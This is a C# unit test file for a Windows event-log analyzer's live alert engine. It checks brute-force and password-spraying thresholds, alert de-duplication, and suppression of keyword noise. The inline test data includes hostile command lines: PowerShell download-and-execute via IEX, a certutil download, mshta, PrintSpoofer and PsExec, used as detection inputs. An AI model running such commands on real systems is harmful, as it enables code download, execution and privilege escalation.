using System;
using System.Collections.Generic;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services.Network;
using Xunit;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>Senior review L10, D12, D24, D25: live alerts are per station and source, de-duplicated, and never raised on a bare keyword.</summary>
    public class LiveAlertNoiseTests
    {
        private const string Ns = "http://schemas.microsoft.com/win/2004/08/events/event";
        private static readonly DateTime T0 = new(2026, 10, 11, 9, 0, 0, DateTimeKind.Utc);

        private static ParsedEvent Failed(string user, string ip, int minute, string host = "WS-01") => new()
        {
            EventId = 4625, MachineName = host, TimeCreated = T0.AddMinutes(minute), Message = "An account failed to log on.",
            XmlData = $"<Event xmlns=\"{Ns}\"><EventData><Data Name=\"TargetUserName\">{user}</Data><Data Name=\"IpAddress\">{ip}</Data></EventData></Event>",
        };

        private static ParsedEvent Cmd(string text) => new() { EventId = 4688, MachineName = "WS-01", TimeCreated = T0, Message = "Process Command Line: " + text };

        [Fact]
        public void Four_wrong_passwords_are_quiet_the_fifth_for_the_same_account_is_one_medium_alert()
        {
            var e = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 4; i++) Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", i)));
            var a = e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 4));
            Assert.NotNull(a);
            Assert.Equal("Medium", a!.Severity);
            Assert.Equal("T1110.001", a.MitreTechniqueId);
            Assert.Contains("ion", a.Explanation);
        }

        [Fact]
        public void Failures_older_than_the_window_or_from_other_sources_do_not_add_up()
        {
            var e = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 4; i++) Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", i * 4)));   // 0,4,8,12 min: never 5 inside 10 min
            Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.6", 13)));
            Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 30, host: "WS-02")));
        }

        /// <summary>The count is the one of the last ten minutes, also after the station wrote one event with its clock a year ahead.</summary>
        [Fact]
        public void A_failure_leaves_the_count_with_its_time_and_a_wrong_clock_does_not_keep_it_there()
        {
            var e = new LiveSecurityMonitoringEngine();
            const int day = 24 * 60;
            Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 365 * day)));
            for (int i = 0; i < 8; i++) Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", i * day)));
            for (int i = 0; i < 4; i++) Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 20 * day + i)));
            Assert.Contains("a primit 5 autentificări eșuate", e.EvaluateLiveEvent(Failed("ION", "10.0.0.5", 20 * day + 4))!.Explanation);
            Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 20 * day + 12)));   // minutes 2, 3, 4 and 12
            Assert.Contains("a primit 5 autentificări eșuate", e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 20 * day + 12))!.Explanation);
            for (int i = 0; i < 9; i++) Assert.Null(e.EvaluateLiveEvent(Failed("cont" + i, "10.0.0.7", 0)));
            for (int i = 9; i < 18; i++) Assert.Null(e.EvaluateLiveEvent(Failed("cont" + i, "10.0.0.7", 11)));
            Assert.Contains("10 conturi diferite", e.EvaluateLiveEvent(Failed("cont18", "10.0.0.7", 11))!.Explanation);
        }

        /// <summary>Events may come late (forwarded from another log), or a little out of order: the late ones neither hide an attack that goes on nor stay in its count.</summary>
        [Fact]
        public void Failures_that_come_late_neither_hide_the_ones_of_now_nor_are_counted_among_them()
        {
            var e = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 4; i++)
            {
                Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 100 + i)));
                Assert.Null(e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", i)));
            }
            Assert.Contains("a primit 5 autentificări eșuate", e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 104))!.Explanation);
            Assert.Contains("a primit 5 autentificări eșuate", e.EvaluateLiveEvent(Failed("ion", "10.0.0.5", 4))!.Explanation);
            foreach (var minute in new[] { 9, 9, 1, 12, 12 }) Assert.Null(e.EvaluateLiveEvent(Failed("ana", "10.0.0.6", minute)));   // the one of minute 1 is no longer in the last ten
            Assert.Contains("a primit 5 autentificări eșuate", e.EvaluateLiveEvent(Failed("ana", "10.0.0.6", 11))!.Explanation);
        }

        /// <summary>An attack brings hundreds of failed logons a second, and they are judged between two refreshes of the window: each costs the same, however many came before it.</summary>
        [Fact]
        public void A_flood_of_failed_logons_does_not_slow_the_live_rules_down()
        {
            static string Last(int count, Func<int, string> user, Func<int, string> ip)
            {
                var (rules, throttle, last) = (new LiveSecurityMonitoringEngine(), new LiveAlertThrottle(), "");
                for (int i = 0; i < count; i++)
                {
                    var e = Failed(user(i), ip(i), 0);
                    e.TimeCreated = T0.AddMilliseconds(5 * i);   // all of them inside the window of ten minutes
                    if (rules.EvaluateLiveEvent(e) is not { } alert) continue;
                    throttle.Admit(alert, e);
                    last = alert.Explanation;
                }
                return last;
            }
            static double Seconds(int count, int times)
            {
                var watch = LogAnalyzer.Testing.WorkClock.StartNew();
                for (int run = 0; run < times; run++)
                {
                    Last(count, _ => "ion", _ => "10.0.0.5");
                    Last(count, i => "cont" + i, _ => "10.0.0.5");
                    Last(count, i => "cont" + i, i => $"10.{i / 250}.0.{i % 250}");
                }
                return watch.Elapsed.TotalSeconds;
            }
            const int count = 20_000;
            Assert.Contains("a primit 20.000 de autentificări eșuate", Last(count, _ => "ion", _ => "10.0.0.5"));
            Assert.Contains("20.000 de conturi diferite", Last(count, i => "cont" + i, _ => "10.0.0.5"));
            Assert.Equal("", Last(count, i => "cont" + i, i => $"10.{i / 250}.0.{i % 250}"));
            // growth, not seconds: the same number of events, in four parts and in one, a moment apart. Each costs the same: the two take as long. With work that grows with the
            // square of the events the whole takes four times as long, in every round; the tests that run beside this one can slow a round down, not all of them
            var rounds = new List<double>();
            while (rounds.Count < 6 && (rounds.Count == 0 || rounds.Min() >= 2))
            {
                var inFour = Seconds(count / 4, 4);
                rounds.Add(Seconds(count, 1) / inFour);
            }
            Assert.True(rounds.Min() < 2, $"{count} events in one run cost, against the same events in four runs: {string.Join(", ", rounds.Select(r => r.ToString("0.0")))} times as much");
        }

        [Fact]
        public void Ten_accounts_from_one_source_is_password_spraying_nine_is_not()
        {
            var e = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 9; i++) Assert.Null(e.EvaluateLiveEvent(Failed("user" + i, "10.0.0.9", 0)));
            var a = e.EvaluateLiveEvent(Failed("user9", "10.0.0.9", 1));
            Assert.Equal("T1110.003", a!.MitreTechniqueId);
            Assert.Equal("High", a.Severity);
        }

        [Theory]
        [InlineData("Am primit un e-mail de phishing de la colegi")]
        [InlineData("powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\ccmcache\\install.ps1")]
        [InlineData("wevtutil qe Security /c:5 /f:text")]
        [InlineData("Invoke-WebRequest https://intranet/raport.pdf")]
        public void A_bare_keyword_or_normal_administration_raises_nothing(string text) =>
            Assert.Null(new LiveSecurityMonitoringEngine().EvaluateLiveEvent(Cmd(text)));

        [Fact]
        public void Windows_own_special_privilege_logon_and_an_ordinary_keyboard_raise_nothing()
        {
            // lab VM 2026-11-06: every 4672 for SYSTEM lists SeImpersonatePrivilege and raised a CRITICAL "Potato" alert at start-up
            var special = new ParsedEvent
            {
                EventId = 4672, MachineName = "WS-01", TimeCreated = T0,
                Message = "Special privileges assigned to new logon.\r\n\r\nSubject:\r\n\tSecurity ID:\t\tSYSTEM\r\n\tAccount Name:\t\tSYSTEM\r\n\tAccount Domain:\t\tNT AUTHORITY\r\n\r\nPrivileges:\t\tSeAssignPrimaryTokenPrivilege\r\n\t\t\tSeTcbPrivilege\r\n\t\t\tSeImpersonatePrivilege\r\n\t\t\tSeDelegateSessionUserImpersonatePrivilege",
            };
            Assert.Null(new LiveSecurityMonitoringEngine().EvaluateLiveEvent(special));
            var keyboard = new ParsedEvent { EventId = 112, MachineName = "WS-01", TimeCreated = T0, Message = "Device HID\\VID_045E&PID_07B2&MI_00\\7&1a2b (HID Keyboard Device) was configured." };
            Assert.Null(new LiveSecurityMonitoringEngine().EvaluateLiveEvent(keyboard));
            Assert.Equal("T1134.001", new LiveSecurityMonitoringEngine().EvaluateLiveEvent(Cmd(@"C:\Users\Public\PrintSpoofer64.exe -i -c cmd"))!.MitreTechniqueId);
        }

        [Theory]
        [InlineData("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "T1059.001")]
        [InlineData("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "T1059.001")]
        [InlineData("certutil -urlcache -f http://x/a.exe a.exe", "T1105")]
        [InlineData("mshta https://x/a.hta", "T1218.005")]
        public void Real_abuse_still_raises_an_alert_with_one_technique(string text, string technique)
        {
            var a = new LiveSecurityMonitoringEngine().EvaluateLiveEvent(Cmd(text));
            Assert.Equal(technique, a!.MitreTechniqueId);
        }

        [Fact]
        public void No_live_alert_carries_a_combined_or_invented_technique()
        {
            var e = new LiveSecurityMonitoringEngine();
            foreach (var ev in new[] { WindowsEvents.DriverLoaded(@"C:\Users\Public\RTCore64.sys"), Cmd("PsExec.exe \\\\LAB-WS02 cmd"), WindowsEvents.ServiceInstalled("x", @"C:\Users\Public\x.exe") })
            {
                var a = e.EvaluateLiveEvent(ev);
                Assert.NotNull(a);
                Assert.Matches(@"^T\d{4}(\.\d{3})?$", a!.MitreTechniqueId);
            }
        }

        [Theory]
        [InlineData("rtcore64.sys loaded")]
        [InlineData("rubber ducky payload")]
        [InlineData("lumma stealer")]
        [InlineData("rowhammer")]
        [InlineData("fansmitter acoustic")]
        public void A_word_in_a_command_is_not_an_alert(string text) => Assert.Null(new LiveSecurityMonitoringEngine().EvaluateLiveEvent(Cmd(text)));

        [Fact]
        public void The_same_alert_on_the_same_station_is_shown_once_and_its_repeats_are_kept_on_it()
        {
            var engine = new LiveSecurityMonitoringEngine();
            var throttle = new LiveAlertThrottle();
            int shown = 0;
            DetectedIssue? first = null;
            for (int i = 0; i < 30; i++)
            {
                var ev = Failed("ion", "10.0.0.5", 0);
                ev.TimeCreated = T0.AddSeconds(i * 10);
                var a = engine.EvaluateLiveEvent(ev);
                if (a is not null && throttle.Admit(a, ev)) { shown++; first ??= a; }
            }
            Assert.Equal(1, shown);
            Assert.Equal(26, first!.RelatedEvents.Count);          // the 5th failure opened it, the 25 after it were added to it
            Assert.Equal(25, throttle.Suppressed);

            var later = Failed("ion", "10.0.0.5", 0);
            later.TimeCreated = T0.AddMinutes(30);
            var again = new DetectedIssue { Title = first.Title, RelatedEvents = new() { later } };
            Assert.True(throttle.Admit(again, later));               // after the window it is a new alert
            Assert.True(throttle.Admit(new DetectedIssue { Title = "x", IsTestAlert = true }, later));
            Assert.True(throttle.Admit(new DetectedIssue { Title = "x", IsTestAlert = true }, later));
        }

        // EventRecord.ToXml() writes single-quoted attributes and the event namespace.
        private static ParsedEvent FailedSingleQuoted(string user, string ip, int minute) => new()
        {
            EventId = 4625, MachineName = "WS-01", TimeCreated = T0.AddMinutes(minute), Message = "An account failed to log on.",
            XmlData = $"<Event xmlns='{Ns}'><System><EventID>4625</EventID></System><EventData><Data Name='TargetUserName'>{user}</Data><Data Name='IpAddress'>{ip}</Data></EventData></Event>",
        };

        [Fact]
        public void Single_quoted_event_xml_is_read_for_the_same_account_and_for_spraying()
        {
            Assert.Equal("ion", LiveSecurityMonitoringEngine.Field(FailedSingleQuoted("ion", "10.0.0.5", 0).XmlData, "TargetUserName"));
            Assert.Equal("ion", LiveSecurityMonitoringEngine.Field(Failed("ion", "10.0.0.5", 0).XmlData, "TargetUserName"));

            var same = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 4; i++) Assert.Null(same.EvaluateLiveEvent(FailedSingleQuoted("ion", "10.0.0.5", i)));
            Assert.Equal("T1110.001", same.EvaluateLiveEvent(FailedSingleQuoted("ion", "10.0.0.5", 4))!.MitreTechniqueId);

            var spray = new LiveSecurityMonitoringEngine();
            for (int i = 0; i < 9; i++) Assert.Null(spray.EvaluateLiveEvent(FailedSingleQuoted("user" + i, "10.0.0.9", 0)));
            Assert.Equal("T1110.003", spray.EvaluateLiveEvent(FailedSingleQuoted("user9", "10.0.0.9", 1))!.MitreTechniqueId);
        }

        [Fact]
        public void A_spray_from_one_address_over_many_accounts_is_shown_once_and_another_source_is_a_new_alert()
        {
            var engine = new LiveSecurityMonitoringEngine();
            var throttle = new LiveAlertThrottle();
            int shown = 0;
            for (int i = 0; i < 30; i++)
            {
                var ev = FailedSingleQuoted("user" + i, "10.0.0.9", 0);
                ev.TimeCreated = T0.AddSeconds(i);
                var a = engine.EvaluateLiveEvent(ev);
                if (a is not null && a.MitreTechniqueId == "T1110.003" && throttle.Admit(a, ev)) shown++;
            }
            Assert.Equal(1, shown);
            Assert.True(throttle.Suppressed >= 20);

            for (int i = 0; i < 10; i++)
            {
                var ev = FailedSingleQuoted("user" + i, "10.0.0.77", 0);
                ev.TimeCreated = T0.AddSeconds(100 + i);
                var a = engine.EvaluateLiveEvent(ev);
                if (a is not null && a.MitreTechniqueId == "T1110.003" && throttle.Admit(a, ev)) shown++;
            }
            Assert.Equal(2, shown);
        }

        [Fact]
        public void The_repeats_line_never_hides_a_warning_or_an_error_and_is_rewritten_only_when_the_count_changes()
        {
            var s = new LiveStatusText();
            Assert.Null(s.Next(0, 0));
            Assert.Contains("repetări", s.Next(0, 3));
            Assert.Null(s.Next(0, 3));                              // unchanged count: leave the text alone
            Assert.Contains("Prea multe evenimente", s.Next(5, 3)); // a dropped-events warning always shows
            Assert.Null(s.Next(0, 3));                              // the tick after the warning does not overwrite it
            Assert.Contains("5 repetări", s.Next(0, 5));            // a changed count updates the line again
            s.Pin();                                                // an error set by the watcher
            Assert.Null(s.Next(0, 9));
            Assert.Contains("9 repetări", s.Next(0, 9));            // one tick later the (changed) count may show again
        }

        [Fact]
        public void Only_the_newest_rows_of_a_big_batch_go_to_the_visible_stream()
        {
            var batch = Enumerable.Range(0, 2000).ToList();
            var shown = LiveStatusText.Newest(batch, 200);
            Assert.Equal(200, shown.Count);
            Assert.Equal(1800, shown[0]);
            Assert.Equal(1999, shown[^1]);
            Assert.Equal(3, LiveStatusText.Newest(new List<int> { 1, 2, 3 }, 200).Count);
        }
    }
}
